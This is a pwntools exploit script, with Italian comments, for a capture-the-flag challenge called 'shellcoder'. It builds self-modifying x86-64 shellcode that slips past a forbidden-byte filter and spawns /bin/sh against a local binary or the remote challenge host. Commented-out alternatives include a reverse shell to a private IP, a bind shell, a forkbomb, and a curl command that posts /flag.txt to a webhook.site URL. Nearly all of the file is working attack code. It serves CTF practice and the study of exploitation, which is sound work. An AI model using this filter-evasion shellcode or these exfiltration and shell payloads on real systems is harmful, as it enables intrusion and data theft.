#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template shellcoder/build/shellcoder
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'shellcoder/build/shellcoder')
context.arch = 'amd64'
context.terminal = ['kitty', '-e']
# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    if args.REMOTE:
        return remote("shellcoder.challs.cyberchallenge.it", 38201)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Full RELRO
# Stack:      Canary found
# NX:         NX enabled
# PIE:        PIE enabled
# SHSTK:      Enabled
# IBT:        Enabled
# Stripped:   No

'''
.rodata:0000000000002004 TRAPS           db  0Fh                 ; DATA XREF: get_code+116↑o
.rodata:0000000000002005 ; _BYTE byte_2005[5]
.rodata:0000000000002005 byte_2005       db 5, 0Fh, 34h, 0CDh, 80h --> b"\x05\x0f\x34\xcd\x80"

'''

# shellcode = shellcraft.cat("/flag.txt")   # Trap
# shellcode = shellcraft.sh()   # Bye
# shellcode = shellcraft.connect("192.168.5.5",9001)+shellcraft.dupsh() # Trap
# shellcode = shellcraft.forkbomb() # Trap
# shellcode = shellcraft.bindsh(9001,'ipv4') # Trap
# shellcode = shellcraft.execve('/bin/sh',['/bin/sh','-c','curl -d "/flag.txt" https://webhook.site/9d6b3b85-c256-486f-a46d-edd0e5348ee7'],0)    # Bye
# shellcode = shellcraft.amd64.linux.sh() # Bye
# shellcode = shellcraft.amd64.crash()  # Bye

'''
Nessuno di questi funziona, quindi il trucco è nel scrivere del SMC (Self Modifying code) in modo che passi i controlli sui byte proibiti, venga eseguito e quindi cambi i byte finali per avere la syscall ben formata. (vera syscall = 0x0f 0x05)
'''



binsh = "/bin/sh"
binsh_encoded = binsh.encode('utf-8')
binsh_int = int.from_bytes(binsh_encoded, byteorder='little')
binsh_hex = hex(binsh_int)

print(f"{binsh} --> {binsh_encoded} --> {binsh_int} --> {binsh_hex}")

avoid = {'\x05', '\x0f', '\x34', '\xcd', '\x80'}

shellcode = asm(f"""
    /*Azzero i registri*/
    xor rsi, rsi
    xor rdx, rdx
                
    /*Metto in binsh in rdi --> non posso fare direttamente mov rdi, binsh_hex perchè a quel punto rdi conterrebbe il numero puro 0x68732f6e69622f, la CPU 
    proverebbe ad andare a quell'indirizzo senza interpretarlo come una stringa, quindi devo fare in modo diverso:*/
    mov rbx, {binsh_hex}        /*Metto binsh in rbx*/
    push rsi

    push rbx                    /*Pusho rbx in cima allo stack */
    mov rdi, rsp                /*Copio in rdi il registro rsp (Stack Pointer), che per definizione contiene l'indirizzo di memoria in cui abbiamo appena salvato la nostra stringa (la cima dello stack). In questo modo, rdi punta correttamente a una zona di memoria valida leggendo la stringa.*/
    
    /*Metto in rax 0x3b*/
    xor rax, rax            /* Azzero rax*/
    mov al, 0x3b            /*Uso 'al' (i primi 8 bit di rax) per evitare byte nuli \x00, se avessi scritto mov rax, 0x3b avrei messo nel registro 48 c7 c0 3b 00 00 00 e magari delle funzioni di lettura potevano smettere di leggere appena letti i byte nulli (little endian sono salvati al contario) */

    
    /* Inizio del Self Modifying code*/
    lea rcx, [rip + finta_syscall]      /*lea sarebbe per "Load Effective Address", carica un indirizzo di memoria, rip è l'instruction pointer, quindi il registro dove si trova la CPU in quel momento, mi serve per poterr scrivere del lo shellcode dinamico per poter calcolare correttamente le distanze tra gli elementi che mi servono, infine "finta_syscall" è l'etichetta in fondo. In questo modo la CPU calcola la distanza tra dove si trova in quel momento e  l'etichetta, e salva in rcx l'indirizzo di memoria esatto in cui si trva il byte 0x0f*/
    inc byte ptr [rcx +1]                  /*inc significa "incrementa di 1", quindi incremento di 1 "rcx +1", quindi l'indirizzo contenuto in rcx avanti di un byte, quindi proprio il byte 0x04, infine byte ptr dice di di modificare esattamente un byte di memoria, per evitare di sporcare byte vicini*/



finta_syscall:  /*La vera syscall sarebbe 0x0f 0x05*/
    .byte 0x0e
    .byte 0x04
""")






print(f"Shellcode len: {len(shellcode)}\nShellcode: {shellcode}")


io = start()

print(io.recvuntil(b"How many bytes?").decode())
io.sendline(str(len(shellcode)).encode())

print(io.recvuntil(b"Shellcode:\n").decode())
io.sendline(shellcode)

print(f"Shellcode hex: {shellcode.hex()}")
print(f"Shellcode len: {len(shellcode)}")

# Verifica che non ci siano null byte
if b'\x00' in shellcode:
    print("ATTENZIONE: null byte trovato!")
    for i, b in enumerate(shellcode):
        if b == 0:
            print(f"  null byte at index {i}")

# Verifica che non ci siano byte proibiti (come coppie)
traps = [b'\x0f\x05', b'\x05\x0f', b'\x34\xcd', b'\xcd\x80']  # adatta alle coppie reali
for trap in traps:
    if trap in shellcode:
        print(f"TRAP trovata: {trap.hex()}")

io.interactive()

